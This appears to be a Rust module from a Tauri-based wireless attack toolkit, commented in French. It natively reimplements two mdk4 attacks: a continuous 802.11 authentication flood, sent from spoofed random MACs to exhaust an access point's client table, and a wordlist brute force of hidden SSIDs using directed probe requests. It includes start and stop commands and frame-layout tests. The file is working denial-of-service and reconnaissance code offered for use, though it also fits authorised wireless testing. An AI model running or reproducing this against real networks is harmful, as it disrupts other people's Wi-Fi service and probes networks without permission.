//! F4 (volet actif, suite) — deux primitives supplémentaires `mdk4` réimplémentées en natif
//! via [`crate::inject`] (même gabarit que `deauth.rs`/`beaconflood.rs`/`pmkid.rs`) :
//! flood d'authentification (équivalent `mdk4 a`) et brute de SSID caché (équivalent
//! `mdk4 p`). Le beacon flood (`mdk4 b`) vit déjà dans `beaconflood.rs`, et le DoS deauth
//! (`mdk4 d`) est redondant avec `deauth.rs` (qui fonctionne déjà) — non réimplémenté ici,
//! conformément à docs/specs-features-hacktricks.md §F4.
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use tauri::{AppHandle, Emitter};

use crate::inject;

static AUTH_RUNNING: Mutex<Option<Arc<AtomicBool>>> = Mutex::new(None);
static AUTH_SENT: AtomicU64 = AtomicU64::new(0);
static PROBE_RUNNING: Mutex<Option<Arc<AtomicBool>>> = Mutex::new(None);

/// Adresse MAC de station aléatoire, localement administrée (même recette que
/// `pmkid::random_station_mac` — pas de dépendance `rand`, horloge+PID suffisent).
fn random_station_mac() -> [u8; 6] {
    let nanos = SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_nanos()).unwrap_or(0);
    let pid = std::process::id() as u128;
    let seed = nanos ^ (pid << 32) ^ 0xA5A5_u128;
    let bytes = seed.to_le_bytes();
    [0x02, bytes[1], bytes[2], bytes[3], bytes[4], bytes[5]]
}

/// Trame 802.11 Authentication, système ouvert, visant l'AP (`bssid`) depuis une station
/// spoofée (`sa`) — même forme que `pmkid::auth_frame`, mais ici en flood continu plutôt
/// qu'en sollicitation ponctuelle : sature la table de clients en cours d'authentification.
fn auth_flood_frame(sa: [u8; 6], bssid: [u8; 6]) -> Vec<u8> {
    let mut f = vec![0xB0, 0x00, 0x00, 0x00]; // FC (Authentication, mgmt) + duration
    f.extend_from_slice(&bssid); // Addr1 destination = AP
    f.extend_from_slice(&sa); // Addr2 source = station spoofée
    f.extend_from_slice(&bssid); // Addr3 BSSID
    f.extend_from_slice(&[0x00, 0x00]); // seq ctrl
    f.extend_from_slice(&0u16.to_le_bytes()); // algorithme : système ouvert
    f.extend_from_slice(&1u16.to_le_bytes()); // numéro de séquence auth : 1 (requête)
    f.extend_from_slice(&0u16.to_le_bytes()); // code de statut (ignoré dans une requête)
    f
}

/// Trame 802.11 Probe Request dirigée vers `bssid`, annonçant `ssid` — un AP qui masque son
/// SSID (ne le diffuse pas en Beacon) répond quand même à une requête qui le nomme
/// explicitement : d'où la brute-force par wordlist (équivalent `mdk4 p`).
fn probe_request_frame(sa: [u8; 6], bssid: [u8; 6], ssid: &str) -> Vec<u8> {
    let mut f = vec![0x40, 0x00, 0x00, 0x00]; // FC (Probe Request, mgmt) + duration
    f.extend_from_slice(&bssid); // Addr1 destination = AP ciblé (pas broadcast : dirigée)
    f.extend_from_slice(&sa); // Addr2 source
    f.extend_from_slice(&bssid); // Addr3 BSSID
    f.extend_from_slice(&[0x00, 0x00]); // seq ctrl

    let ssid = &ssid.as_bytes()[..ssid.len().min(32)];
    f.push(0x00); // tag SSID
    f.push(ssid.len() as u8);
    f.extend_from_slice(ssid);

    f.push(0x01); // tag Supported Rates
    f.push(4);
    f.extend_from_slice(&[0x82, 0x84, 0x8b, 0x96]); // 1,2,5.5,11 Mbps
    f
}

/// Démarre un flood d'Authentication vers `bssid` sur `channel` (idempotent).
pub fn auth_flood_start(app: AppHandle, bssid: String, channel: u32) -> Result<(), String> {
    {
        let guard = AUTH_RUNNING.lock().map_err(|_| "verrou empoisonné")?;
        if guard.is_some() {
            return Err("un auth flood est déjà en cours".to_owned());
        }
    }
    let bssid_bytes = inject::parse_mac(&bssid)?;
    crate::monitor::on(channel)?;

    let running = Arc::new(AtomicBool::new(true));
    AUTH_SENT.store(0, Ordering::Relaxed);
    if let Ok(mut guard) = AUTH_RUNNING.lock() {
        *guard = Some(running.clone());
    }
    thread::spawn(move || {
        while running.load(Ordering::Relaxed) {
            for _ in 0..8 {
                if !running.load(Ordering::Relaxed) {
                    break;
                }
                let sa = random_station_mac();
                let frame = [inject::radiotap(0x02), auth_flood_frame(sa, bssid_bytes)].concat();
                let _ = inject::send(&frame); // flood best-effort, comme deauth::start
                AUTH_SENT.fetch_add(1, Ordering::Relaxed);
            }
            let _ = app.emit("nsdeck-authflood", serde_json::json!({ "sent": AUTH_SENT.load(Ordering::Relaxed) }));
            thread::sleep(Duration::from_millis(80));
        }
    });
    Ok(())
}

pub fn auth_flood_stop() {
    if let Ok(mut guard) = AUTH_RUNNING.lock() {
        if let Some(running) = guard.take() {
            running.store(false, Ordering::Relaxed);
        }
    }
}

/// Émet une requête de sondage dirigée par entrée de `wordlist` vers `bssid` (déjà sur le
/// bon canal, moniteur actif — même contrat que `pmkid::solicit`, cette fonction n'ajoute
/// aucune capture : le SSID réel révélé par l'AP, s'il répond, doit être lu dans la capture
/// déjà en cours ailleurs). Interrompable via [`probe_bruteforce_stop`]. Renvoie le nombre de
/// requêtes effectivement émises (peut être inférieur à `wordlist.len()` si interrompu).
pub fn probe_bruteforce(bssid: &str, wordlist: Vec<String>) -> Result<u32, String> {
    {
        let guard = PROBE_RUNNING.lock().map_err(|_| "verrou empoisonné")?;
        if guard.is_some() {
            return Err("une brute de SSID est déjà en cours".to_owned());
        }
    }
    let bssid_bytes = inject::parse_mac(bssid)?;
    if wordlist.is_empty() {
        return Err("wordlist vide".to_owned());
    }

    let running = Arc::new(AtomicBool::new(true));
    if let Ok(mut guard) = PROBE_RUNNING.lock() {
        *guard = Some(running.clone());
    }
    let mut sent = 0u32;
    for candidate in &wordlist {
        if !running.load(Ordering::Relaxed) {
            break;
        }
        if candidate.is_empty() || candidate.len() > 32 {
            continue; // entrée invalide de la wordlist : ignorée, pas fatale
        }
        let sa = random_station_mac();
        let frame = [inject::radiotap(0x02), probe_request_frame(sa, bssid_bytes, candidate)].concat();
        inject::send(&frame)?;
        sent += 1;
        thread::sleep(Duration::from_millis(50));
    }
    if let Ok(mut guard) = PROBE_RUNNING.lock() {
        *guard = None;
    }
    Ok(sent)
}

pub fn probe_bruteforce_stop() {
    if let Ok(mut guard) = PROBE_RUNNING.lock() {
        if let Some(running) = guard.take() {
            running.store(false, Ordering::Relaxed);
        }
    }
}

pub fn auth_flood_active() -> bool {
    AUTH_RUNNING.lock().map(|g| g.is_some()).unwrap_or(false)
}

pub fn probe_bruteforce_active() -> bool {
    PROBE_RUNNING.lock().map(|g| g.is_some()).unwrap_or(false)
}

/// Arrête les deux opérations (équivalent `mdk_stop` du spec, qui couvre toute la suite).
pub fn stop_all() {
    auth_flood_stop();
    probe_bruteforce_stop();
}

#[tauri::command]
pub async fn mdk_auth_flood_start(app: AppHandle, bssid: String, channel: u32) -> Result<(), String> {
    tauri::async_runtime::spawn_blocking(move || auth_flood_start(app, bssid, channel))
        .await
        .map_err(|error| error.to_string())?
}

#[tauri::command]
pub fn mdk_auth_flood_stop() {
    auth_flood_stop();
}

#[tauri::command]
pub async fn mdk_probe_brute(bssid: String, wordlist: Vec<String>) -> Result<u32, String> {
    tauri::async_runtime::spawn_blocking(move || probe_bruteforce(&bssid, wordlist))
        .await
        .map_err(|error| error.to_string())?
}

#[tauri::command]
pub fn mdk_stop() {
    stop_all();
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn auth_flood_frame_layout() {
        let f = auth_flood_frame([0xaa; 6], [0xbb; 6]);
        assert_eq!(f.len(), 4 + 6 + 6 + 6 + 2 + 2 + 2 + 2);
        assert_eq!(&f[0..4], &[0xB0, 0x00, 0x00, 0x00]);
        assert_eq!(&f[4..10], &[0xbb; 6]); // Addr1 = AP
        assert_eq!(&f[10..16], &[0xaa; 6]); // Addr2 = station spoofée
        assert_eq!(u16::from_le_bytes([f[24], f[25]]), 0); // algo = open
    }

    #[test]
    fn probe_request_frame_layout() {
        let f = probe_request_frame([0xaa; 6], [0xbb; 6], "HiddenNet");
        assert_eq!(&f[0..4], &[0x40, 0x00, 0x00, 0x00]);
        assert_eq!(&f[4..10], &[0xbb; 6]); // Addr1 = AP dirigé (pas broadcast)
        let ssid_tag_offset = 4 + 6 + 6 + 6 + 2;
        assert_eq!(f[ssid_tag_offset], 0x00);
        assert_eq!(f[ssid_tag_offset + 1], 9);
        assert_eq!(&f[ssid_tag_offset + 2..ssid_tag_offset + 11], b"HiddenNet");
    }

    #[test]
    fn probe_request_truncates_oversized_ssid() {
        let f = probe_request_frame([0; 6], [0; 6], &"A".repeat(40));
        let ssid_tag_offset = 4 + 6 + 6 + 6 + 2;
        assert_eq!(f[ssid_tag_offset + 1], 32);
    }

    #[test]
    fn random_station_mac_is_locally_administered() {
        let mac = random_station_mac();
        assert_eq!(mac[0] & 0x02, 0x02);
    }

    #[test]
    fn probe_bruteforce_rejects_invalid_bssid_or_empty_wordlist() {
        assert!(probe_bruteforce("not-a-mac", vec!["X".to_owned()]).is_err());
        assert!(probe_bruteforce("aa:bb:cc:dd:ee:ff", vec![]).is_err());
    }

    #[test]
    fn probe_bruteforce_skips_invalid_entries_without_sending() {
        // Toutes les entrées sont invalides (vide, trop longue) → `continue` à chaque
        // itération, `inject::send` n'est jamais atteint (pas de matériel requis ici).
        let bad = vec!["".to_owned(), "A".repeat(40)];
        assert_eq!(probe_bruteforce("aa:bb:cc:dd:ee:ff", bad), Ok(0));
    }
}
